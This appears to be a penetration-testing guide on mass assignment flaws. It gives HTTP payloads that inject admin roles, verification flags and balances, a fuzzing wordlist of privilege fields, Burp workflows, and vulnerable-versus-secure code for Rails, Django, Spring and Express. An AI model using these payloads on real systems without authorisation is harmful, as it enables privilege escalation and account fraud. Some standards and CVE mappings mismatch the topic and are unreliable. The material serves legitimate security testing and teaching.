# Mass Assignment Vulnerabilities

> **OWASP Mapping:** WSTG-BUSL-08 — Test Upload of Unexpected File Types
> **OWASP Top 10:** A08:2021 — Software and Data Integrity Failures
> **CWE:** CWE-915 — Improperly Controlled Modification of Dynamically-Determined Object Attributes
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Mass assignment (also called auto-binding, object injection, or over-posting) occurs when an application automatically binds HTTP request parameters to internal object properties without explicitly filtering which properties the user is allowed to set. An attacker who discovers that an API response includes a field like `"isAdmin": false` can attempt to include `"isAdmin": true` in their next request, and the application may blindly accept it.

This vulnerability class is widespread because modern web frameworks are designed to make data binding convenient. Rails, Django, Spring, Express, and Laravel all provide mechanisms that map incoming request data to model objects. When developers rely on these defaults without restricting which fields can be set by the user, the entire object model becomes the attack surface.

Mass assignment is particularly dangerous because it often leads to privilege escalation, authentication bypass, or financial manipulation -- and it does so through perfectly valid, well-formed requests that produce no errors. Detection is difficult because the request contains legitimate-looking data in the expected format.

---

## Technical Deep-Dive

### Finding Mass Assignment Vulnerabilities

The discovery process follows a consistent pattern:

**Step 1: Observe API responses for extra fields**

When you read a resource, the API typically returns more fields than you submitted when creating it:

```http
# Create a user
POST /api/users HTTP/1.1
Content-Type: application/json

{"username": "testuser", "email": "test@example.com", "password": "P@ssw0rd!"}

# Response reveals internal fields
HTTP/1.1 201 Created
{
  "id": 1234,
  "username": "testuser",
  "email": "test@example.com",
  "role": "user",
  "isAdmin": false,
  "verified": false,
  "balance": 0.00,
  "permissions": ["read"],
  "created_at": "2026-03-08T12:00:00Z",
  "approved": false,
  "tier": "free"
}
```

Every field in that response is a potential mass assignment target.

**Step 2: Try adding discovered fields to write requests**

```http
POST /api/users HTTP/1.1
Content-Type: application/json

{
  "username": "attacker",
  "email": "attacker@evil.com",
  "password": "P@ssw0rd!",
  "role": "admin",
  "isAdmin": true,
  "verified": true,
  "balance": 99999.99,
  "permissions": ["read", "write", "admin"],
  "approved": true,
  "tier": "enterprise"
}
```

**Step 3: Verify the result**

```http
GET /api/users/me HTTP/1.1
Authorization: Bearer new_token
```

Check whether any of the injected fields were accepted.

### Common Exploitable Fields

| Field | Impact |
|---|---|
| `role`, `user_role`, `userType` | Privilege escalation to admin |
| `isAdmin`, `is_admin`, `admin` | Direct admin access |
| `verified`, `email_verified` | Skip email verification |
| `approved`, `is_approved` | Bypass approval workflows |
| `balance`, `credits`, `wallet` | Financial manipulation |
| `permissions`, `scopes` | Granular privilege escalation |
| `password_hash`, `encrypted_password` | Direct password override |
| `reset_token`, `confirmation_token` | Account takeover |
| `org_id`, `tenant_id`, `company_id` | Cross-tenant access |
| `subscription_tier`, `plan` | Feature unlock |
| `rate_limit`, `quota` | Bypass usage limits |
| `created_at`, `updated_at` | Audit log manipulation |
| `deleted`, `is_active`, `status` | Undelete or deactivate accounts |

### Framework-Specific Behaviors

#### Ruby on Rails

Rails historically auto-bound all request parameters to ActiveRecord models. After CVE-2012-2661 (GitHub mass assignment incident), Rails introduced Strong Parameters:

```ruby
# Vulnerable (Rails 3 without attr_accessible)
User.new(params[:user])  # Binds ALL parameters

# Secure (Rails 4+ with Strong Parameters)
def user_params
  params.require(:user).permit(:username, :email, :password)
end
User.new(user_params)  # Only binds permitted fields
```

**Testing Rails applications:**
- Look for `params.permit!` in error messages or source code leaks (permits everything)
- Check if the API accepts parameters not shown in forms
- Test both JSON and form-encoded requests -- sometimes parameter filtering differs

#### Django

Django uses forms and serializers to control binding:

```python
# Vulnerable - directly updating from request data
user.__dict__.update(request.data)

# Or using Model.objects.create(**request.data)

# Secure - using a form/serializer with explicit fields
class UserSerializer(serializers.ModelSerializer):
    class Meta:
        model = User
        fields = ['username', 'email', 'password']
        read_only_fields = ['is_staff', 'is_superuser']
```

**Testing Django applications:**
- Try setting `is_staff`, `is_superuser`, `is_active` fields
- Test Django REST Framework endpoints for fields in the serializer's model that aren't in `fields`
- Check for `exclude` instead of `fields` in serializers (may miss newly added sensitive fields)

#### Spring (Java)

Spring MVC automatically binds request parameters to Java objects:

```java
// Vulnerable - binds all matching request parameters
@PostMapping("/register")
public String register(@ModelAttribute User user) {
    userService.save(user);
    return "redirect:/dashboard";
}

// Secure - using @InitBinder to restrict fields
@InitBinder
public void initBinder(WebDataBinder binder) {
    binder.setDisallowedFields("role", "admin", "approved");
}
```

**Testing Spring applications:**
- Java objects often have many properties from inheritance (try `class.classLoader` for RCE in older versions)
- Test with nested objects: `address.city`, `profile.role`
- Spring Boot Actuator endpoints may reveal the model structure

#### Express.js / Node.js

```javascript
// Vulnerable - Mongoose/Sequelize direct binding
app.post('/api/users', async (req, res) => {
    const user = await User.create(req.body);  // All fields from body
    res.json(user);
});

// Secure - explicit field selection
app.post('/api/users', async (req, res) => {
    const { username, email, password } = req.body;
    const user = await User.create({ username, email, password });
    res.json(user);
});
```

**Testing Express applications:**
- Try adding `__proto__` fields for prototype pollution (related but distinct vulnerability)
- Test with both flat and nested JSON structures
- Check for Mongoose schema fields using error messages from invalid data types

### Mass Assignment in Registration

Registration is a high-value target because it creates new objects with attacker-controlled data:

```http
POST /api/register HTTP/1.1
Content-Type: application/json

{
  "username": "newadmin",
  "email": "admin@evil.com",
  "password": "P@ssw0rd!",
  "role": "admin"
}
```

**Escalation techniques during registration:**

```json
// Try different field names for the same concept
{"admin": true}
{"isAdmin": true}
{"is_admin": true}
{"user_type": "admin"}
{"role": "administrator"}
{"role_id": 1}
{"group": "admins"}
{"access_level": 9999}
```

If one naming convention doesn't work, try others. Developers may use any convention.

### Mass Assignment in Profile Update

Profile update endpoints are equally valuable because they modify existing objects:

```http
# Normal profile update
PUT /api/users/me HTTP/1.1
{"display_name": "New Name", "bio": "Updated bio"}

# Mass assignment attempt
PUT /api/users/me HTTP/1.1
{
  "display_name": "New Name",
  "bio": "Updated bio",
  "role": "admin",
  "email_verified": true,
  "subscription": "enterprise"
}
```

Profile updates may have different parameter filtering than registration, so test both independently.

### Mass Assignment in API PUT/PATCH Requests

**PUT vs. PATCH behavior:**

PUT typically replaces the entire object, while PATCH modifies specified fields. This difference can affect mass assignment:

```http
# PATCH - only modifies specified fields
PATCH /api/users/1234 HTTP/1.1
{"role": "admin"}

# PUT - replaces entire object, may reset protections
PUT /api/users/1234 HTTP/1.1
{
  "username": "testuser",
  "email": "test@example.com",
  "role": "admin",
  "verified": true
}
```

Some applications filter parameters differently for PUT vs. PATCH. Test both methods.

### JSON Merge Patch Exploitation

RFC 7396 JSON Merge Patch has specific semantics that can be exploited:

```http
PATCH /api/users/1234 HTTP/1.1
Content-Type: application/merge-patch+json

{
  "role": "admin",
  "permissions": null
}
```

Setting a field to `null` in a merge patch means "remove this field." If the application removes permission restrictions when the field is null, this can escalate privileges.

**Nested object manipulation:**
```json
{
  "profile": {
    "settings": {
      "role": "admin",
      "mfa_enabled": false
    }
  }
}
```

### Discovery Techniques

**Parameter wordlist for fuzzing:**
```
role, admin, isAdmin, is_admin, user_type, userType, type, level,
access_level, accessLevel, group, groups, permissions, perm, perms,
scope, scopes, privilege, privileges, verified, email_verified,
emailVerified, approved, is_approved, isApproved, active, is_active,
isActive, status, tier, plan, subscription, balance, credit, credits,
wallet, points, org_id, orgId, tenant_id, tenantId, company_id,
companyId, department, dept, manager, manager_id, managerId
```

**Using Burp Intruder for parameter discovery:**
1. Capture a legitimate POST/PUT request
2. Add one parameter at a time from the wordlist
3. Compare response lengths -- a different length may indicate the parameter was accepted
4. Use the "Cluster Bomb" attack type with parameter names and values

**Source code indicators (when available):**
- Model definitions listing all fields
- Database migration files showing column names
- API documentation showing internal fields
- GraphQL introspection revealing the full schema

### Burp Suite Techniques

**Repeater for Parameter Testing:**
1. Capture a write request (POST, PUT, PATCH)
2. Send to Repeater
3. Add suspected extra parameters one at a time
4. Send and compare: does the response include the new field?
5. Verify by reading the object back (GET request)

**Comparing Responses:**
1. Save the response from a legitimate request
2. Add mass assignment parameters
3. Use Burp Comparer to diff the responses
4. Fields that change in the response confirm successful assignment

---

## Detection & Mitigation Awareness

**Detection indicators:**
- Requests containing parameters not present in the application's forms or documented API
- User objects modified with fields that the user interface does not expose
- Privilege changes that do not correspond to admin actions in audit logs
- Registration requests with an unusual number of parameters

**Common defenses pentesters will encounter:**
- Allow-lists (whitelists) of permitted parameters per endpoint
- Separate DTOs (Data Transfer Objects) that only include user-settable fields
- Read-only field annotations in serializers
- Input validation middleware that strips unknown parameters
- Role-based field access: different users can set different fields

---

## Cross-References

- [Privilege Escalation](../05-authorization-attacks/privilege-escalation.md) -- mass assignment as a privilege escalation vector
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) -- API-specific mass assignment patterns
- [Logic Flaw Methodology](logic-flaw-methodology.md) -- identifying implicit trust in data binding
- [GraphQL Testing](../09-api-and-modern-stack/graphql-testing.md) -- mass assignment via GraphQL mutations

---

## References

- OWASP API Security Top 10: API6:2023 Unrestricted Access to Sensitive Business Flows
- CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes
- CVE-2012-2661: Ruby on Rails GitHub mass assignment incident
- PortSwigger Web Security Academy: Mass Assignment
- OWASP Mass Assignment Cheat Sheet
- Spring Framework CVE-2022-22965 (Spring4Shell) -- mass assignment leading to RCE
